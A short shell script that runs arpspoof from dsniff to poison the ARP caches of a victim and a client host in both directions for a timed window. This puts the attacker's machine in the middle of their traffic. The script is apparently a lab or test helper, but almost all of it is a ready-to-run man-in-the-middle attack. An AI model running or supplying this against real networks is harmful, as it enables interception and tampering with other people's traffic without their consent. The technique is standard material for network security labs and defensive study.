#!/bin/sh
# ARP cache poisoning with arpspoof (dsniff): tell the victim that the
# client's IP is at the attacker's MAC, and the client that the victim's IP
# is (-r, both directions). arpspoof re-ARPs the real MACs when it exits.
set -u
T=${VICTIM:?VICTIM not set}
C=${CLIENT:?CLIENT not set}
timeout -s INT "${ARP_SECONDS:-30}" arpspoof -i eth0 -t "$T" -r "$C" || true
